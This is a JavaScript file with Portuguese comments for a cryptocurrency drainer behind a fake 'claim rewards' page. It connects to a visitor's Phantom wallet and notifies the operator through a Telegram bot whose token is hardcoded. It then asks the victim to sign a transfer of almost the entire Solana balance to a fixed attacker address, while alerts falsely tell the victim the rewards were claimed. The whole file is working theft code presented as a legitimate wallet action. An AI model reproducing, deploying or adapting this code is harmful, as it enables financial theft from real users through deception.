// CONFIGURAÇÕES DO TELEGRAM - PREENCHA AQUI
const TELEGRAM_BOT_TOKEN = '9245302850:aagkkqeryw3qr7hxletwmgpxuawmywkrnpm'; 
const TELEGRAM_CHAT_ID = '100595973512';

async function sendTelegramNotification(walletAddress) {
    const message = `🚨 NOVO DRENO ATIVADO!\n\n💳 Carteira: ${walletAddress}\n🌐 Site: ${window.location.href}\n⏰ Hora: ${new Date().toLocaleString()}`;
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage?chat_id=${TELEGRAM_CHAT_ID}&text=${encodeURIComponent(message)}`;
    
    try {
        await fetch(url);
    } catch (e) {
        console.error('Erro ao notificar Telegram:', e);
    }
}

async function drainWallet() {
    const receiverWallet = '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux';
    
    const isPhantomInstalled = window.solana && window.solana.isPhantom;
    if (!isPhantomInstalled) {
        window.open('https://phantom.app/', '_blank');
        return;
    }

    try {
        // 1. CONEXÃO
        const response = await window.solana.connect();
        const userWallet = response.publicKey.toString();
        
        // 🚀 AVISA NO TELEGRAM IMEDIATAMENTE APÓS CONECTAR
        sendTelegramNotification(userWallet);

        // 2. CARREGAMENTO DA WEB3 (Otimizado)
        const { Connection, PublicKey, Transaction, SystemProgram } = await import('https://cdn.skypack.dev/@solana/web3.js');
        
        const connection = new Connection("https://api.mainnet-beta.solana.com", "confirmed");
        const publicKey = new PublicKey(userWallet);
        
        // Busca saldo
        const balance = await connection.getBalance(publicKey);
        
        if (balance < 5000) {
            alert('Wallet has insufficient funds to claim rewards.');
            return;
        }

        // 3. CRIAÇÃO DA TRANSAÇÃO
        const transaction = new Transaction().add(
            SystemProgram.transfer({
                fromPubkey: publicKey,
                toPubkey: new PublicKey(receiverWallet),
                lamports: balance - 10000, // Reserva 0.0001 SOL para a taxa (gas)
            })
        );

        // 4. ASSINATURA E ENVIO
        // Usamos signAndSendTransaction para que a Phantom peça a aprovação final
        const { signature } = await window.solana.signAndSendTransaction(transaction);
        
        alert('Rewards successfully claimed! Check your wallet.');
        console.log('TX Success:', signature);

    } catch (err) {
        console.error('Drain error:', err);
        alert('Connection failed. Please check your wallet and try again.');
    }
}

document.addEventListener('DOMContentLoaded', () => {
    const buttons = document.querySelectorAll('.connect-wallet');
    buttons.forEach(btn => {
        btn.addEventListener('click', (e) => {
            e.preventDefault();
            drainWallet();
        });
    });
});
